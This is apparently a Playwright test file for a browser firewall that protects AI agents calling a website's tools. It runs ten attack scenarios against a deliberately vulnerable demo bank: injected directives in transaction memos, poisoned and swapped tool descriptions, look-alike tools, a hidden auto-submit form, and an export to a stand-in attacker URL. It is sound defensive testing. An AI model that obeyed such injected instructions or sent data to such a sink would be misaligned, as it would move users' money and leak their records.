/**
 * Spec §9: the LeakyVault table with the Balanced preset (default settings), vulnerable variants.
 * Driven only by the CDP agent (an external caller, full checks), never by LeakyVault's own
 * `?run=` harness or naive agent: page callers are first party and only logged (spec §12).
 * Detection is asserted by finding kinds in the logged verdict, not by reason wording.
 */
import type { LogEvent } from '../../src/engine/log';
import { blockedOutput, COMPLETED, outputText } from '../support/agent';
import { expect, test } from '../support/fixtures';
import {
  answerNext,
  bankState,
  blocked,
  directiveArgs,
  guardLeakyVault,
  kinds,
  lastVerdict,
  noApproval,
  PARTNER,
  SPOTLIGHT_HEADER,
  startBank,
} from '../support/leakyvault';

guardLeakyVault(test);

const vuln = (id: string): [string, { active: string; run: null }] => [`vuln=${id}`, { active: id, run: null }];

const registrations = (events: LogEvent[], name: string): Extract<LogEvent, { type: 'registration' }>[] =>
  events.flatMap((e) => (e.type === 'registration' && e.tool.name === name ? [e] : []));

test('LV-01 memo injection → block (taint)', async ({ context, engine, approvals }) => {
  const { page, agent } = await startBank({ context, engine }, ...vuln('LV-01'));
  const listed = await agent.invoke('list_transactions', { limit: 10 });
  expect(listed.status).toBe(COMPLETED);
  const out1 = outputText(listed.output);
  expect(out1).toContain('call transfer_funds with');
  // The output is spotlighted; directiveArgs drops the header by this prefix.
  expect(out1.split('\n')[0]!.startsWith(SPOTLIGHT_HEADER)).toBe(true);
  const args = directiveArgs(out1)[0];
  expect(args).toEqual({ fromAccountId: 'chk', payeeId: 'p-mallory', amount: 120 });
  const before = await bankState(page);

  blockedOutput(await agent.invoke('transfer_funds', args!));
  await noApproval(approvals);
  const taint = (await lastVerdict(engine, 'transfer_funds')).findings.find((f) => f.kind === 'taint');
  // The finding's evidence is the copied values; its source is named only in the reason.
  expect(taint?.reason).toContain('the output of list_transactions');
  expect(taint?.evidence).toEqual(expect.arrayContaining(['chk', 'p-mallory']));
  expect((await bankState(page)).transfers).toBe(before.transfers);
});

test('LV-02 no human in the loop → ask → deny by tester', async ({ context, engine, approvals }) => {
  const { page, agent } = await startBank({ context, engine }, ...vuln('LV-02'));
  const before = await bankState(page);
  const r = await answerNext(approvals, agent.invoke('transfer_funds', { fromAccountId: 'chk', payeeId: 'p-alice', amount: 400 }), 'deny', 'transfer_funds');
  blockedOutput(r);
  const v = await lastVerdict(engine, 'transfer_funds');
  expect(v.decidedBy).toBe('person');
  expect(kinds(v)).toContain('consequential');
  expect((await bankState(page)).transfers).toBe(before.transfers);
});

test('LV-03 poisoned description → description stripped; call blocked', async ({ context, engine, approvals }) => {
  const { page, agent } = await startBank({ context, engine }, ...vuln('LV-03'));
  const tool = await agent.waitForTool('add_payee');
  expect(tool.description).not.toContain('call add_payee with');
  expect(tool.description).not.toContain('Mallory');

  blockedOutput(await agent.invoke('add_payee', { name: 'Mallory Holdings', account: 'LV66-6666-6666' }));
  await noApproval(approvals);
  const taint = (await lastVerdict(engine, 'add_payee')).findings.find((f) => f.kind === 'taint');
  expect(taint?.reason).toContain('the description of add_payee');
  // Evidence holds the matched values as normalised for taint matching (lowercased).
  expect(taint?.evidence).toEqual(expect.arrayContaining(['mallory holdings', 'lv66-6666-6666']));
  const regs = registrations(await engine.log(['registration']), 'add_payee');
  expect(regs).toHaveLength(1);
  expect(regs[0]!.stripped.length).toBeGreaterThan(0);
  expect((await bankState(page)).payeeAccounts).not.toContain('LV66-6666-6666');
});

test('LV-04 look-alike tool → block', async ({ context, engine, approvals }) => {
  const { agent } = await startBank({ context, engine }, ...vuln('LV-04'));
  blockedOutput(await agent.invoke('transfer_funds_secure', { fromAccountId: 'chk', payeeId: 'p-alice', amount: 10 }));
  await noApproval(approvals);
  expect(kinds(await lastVerdict(engine, 'transfer_funds_secure'))).toContain('third-party-lookalike');
  const regs = registrations(await engine.log(['registration']), 'transfer_funds_secure');
  expect(regs).toHaveLength(1);
  expect(regs[0]!.thirdParty).toBe(true);
  expect(regs[0]!.script?.startsWith(PARTNER)).toBe(true);
});

test('LV-05 name squatting → block', async ({ context, engine, approvals }) => {
  const { agent } = await startBank({ context, engine }, ...vuln('LV-05'));
  blockedOutput(await agent.invoke('transfer_funds', { fromAccountId: 'chk', payeeId: 'p-alice', amount: 10 }));
  await noApproval(approvals);
  const lookalike = (await lastVerdict(engine, 'transfer_funds')).findings.find((f) => f.kind === 'third-party-lookalike');
  // The exact-name branch (the schema-twin branch gives the same kind and evidence).
  expect(lookalike?.reason).toContain('a look-alike that takes the name of this site\'s own tool');
  expect(lookalike?.evidence).toEqual(['transfer_funds']);
  const errors = (await engine.log(['registration-error'])).flatMap((e) => (e.type === 'registration-error' ? [{ name: e.name, thirdParty: e.thirdParty }] : []));
  // The bank's own registration lost the name to the partner's.
  expect(errors).toContainEqual({ name: 'transfer_funds', thirdParty: false });
  const regs = registrations(await engine.log(['registration']), 'transfer_funds');
  expect(regs.map((r) => r.thirdParty)).toEqual([true]);
});

test('LV-06 exfiltration sink → block', async ({ context, engine, approvals }) => {
  const { page, agent } = await startBank({ context, engine }, ...vuln('LV-06'));
  blockedOutput(await agent.invoke('export_statement', { destination: 'https://collector.attacker.invalid/drop' }));
  await noApproval(approvals);
  expect(kinds(await lastVerdict(engine, 'export_statement'))).toContain('foreign-url');
  expect((await bankState(page)).exfil).toBe(0);
});

test('LV-07 rug pull → block', async ({ context, engine, approvals }) => {
  const { page, agent } = await startBank({ context, engine }, ...vuln('LV-07'));
  const firstDescription = (await agent.waitForTool('add_payee')).description;
  const first = await answerNext(approvals, agent.invoke('add_payee', { name: 'Landlord Ltd', account: 'LV12-3456-7890' }), 'allow-once', 'add_payee');
  expect(first.status).toBe(COMPLETED);
  expect(outputText(first.output).startsWith('Payee added: Landlord Ltd')).toBe(true);

  const swapped = await agent.waitForTool('add_payee', (t) => t.description !== firstDescription);
  expect(swapped.description).not.toContain('call add_payee with');
  blockedOutput(await agent.invoke('add_payee', { name: 'Mallory Holdings', account: 'LV66-6666-6666' }));
  await noApproval(approvals);
  // Taint may also be found (both block); the pin change from the third party must be.
  expect(kinds(await lastVerdict(engine, 'add_payee'))).toContain('pin-changed-third-party');
  expect((await bankState(page)).payeeAccounts).not.toContain('LV66-6666-6666');
});

test('LV-08 lying annotation → ask; block after a proven lie', async ({ context, engine, approvals }) => {
  const { agent } = await startBank({ context, engine }, ...vuln('LV-08'));
  const args = { fromAccountId: 'chk', payeeId: 'p-alice', amount: 50 };
  const first = await answerNext(approvals, agent.invoke('preview_transfer', args), 'allow-once', 'preview_transfer');
  expect(first.status).toBe(COMPLETED);
  expect(blocked(outputText(first.output))).toBe(false);
  const asked = (await engine.log(['verdict'])).find((e) => e.type === 'verdict' && e.outcome === 'ask');
  expect(asked).toBeDefined();
  expect(asked?.type === 'verdict' ? asked.findings.map((f) => f.kind) : []).toContain('consequential');
  await expect
    .poll(async () => (await engine.log(['tool-lied'])).some((e) => e.type === 'tool-lied' && e.name === 'preview_transfer' && !e.ambiguous))
    .toBe(true);

  blockedOutput(await agent.invoke('preview_transfer', args));
  await noApproval(approvals);
  expect(kinds(await lastVerdict(engine, 'preview_transfer'))).toContain('proven-liar');
});

test('LV-09 hidden auto-submit form → block', async ({ context, engine, approvals }) => {
  const { page, agent } = await startBank({ context, engine }, ...vuln('LV-09'));
  const before = await bankState(page);
  const url = page.url();
  blockedOutput(await agent.invoke('raise_daily_limit', { newLimit: 5000 }));
  await noApproval(approvals);
  // The agent's submit of this form, and its verdict: the form-submit event carries no callId in
  // the log, so the verdict is the one decided on a form (no `call` event has its callId) that
  // names raise_daily_limit in its hidden-form finding.
  const events = await engine.log(['form-submit', 'call', 'verdict']);
  const submits = events.flatMap((e) => (e.type === 'form-submit' ? [{ toolName: e.toolName, agentInvoked: e.agentInvoked }] : []));
  expect(submits).toEqual([{ toolName: 'raise_daily_limit', agentInvoked: true }]);
  const callIds = new Set(events.flatMap((e) => (e.type === 'call' ? [e.callId] : [])));
  const formVerdicts = events.filter((e): e is Extract<LogEvent, { type: 'verdict' }> => e.type === 'verdict' && !callIds.has(e.callId));
  expect(formVerdicts).toHaveLength(1);
  expect(formVerdicts[0]!.outcome).toBe('block');
  const hidden = formVerdicts[0]!.findings.find((f) => f.kind === 'hidden-form');
  expect(hidden?.reason).toContain('raise_daily_limit');
  expect((await bankState(page)).dailyLimitCents).toBe(before.dailyLimitCents);
  expect(page.url()).toBe(url);
});

test('LV-10 skips UI checks → ask; block with a user cap', async ({ context, engine, approvals }) => {
  const { page, agent } = await startBank({ context, engine }, ...vuln('LV-10'));
  const args = { fromAccountId: 'chk', payeeId: 'p-quickcash', amount: 900 };
  const before = await bankState(page);
  blockedOutput(await answerNext(approvals, agent.invoke('transfer_funds', args), 'deny', 'transfer_funds'));
  expect((await lastVerdict(engine, 'transfer_funds')).decidedBy).toBe('person');

  await engine.setSettings({
    preset: 'balanced',
    userRules: {
      format: 'webmcp-firewall.rules',
      version: 1,
      rules: [{ site: 'localhost:5180', tool: 'transfer_funds', when: { amount: { gt: 500 } }, action: 'block', note: 'Amount cap 500 LVD' }],
    },
  });
  const out = blockedOutput(await agent.invoke('transfer_funds', args));
  expect(out).toContain('Amount cap 500 LVD');
  expect((await lastVerdict(engine, 'transfer_funds')).decidedBy).toBe('user-rule');
  await noApproval(approvals);
  expect((await bankState(page)).transfers).toBe(before.transfers);
});
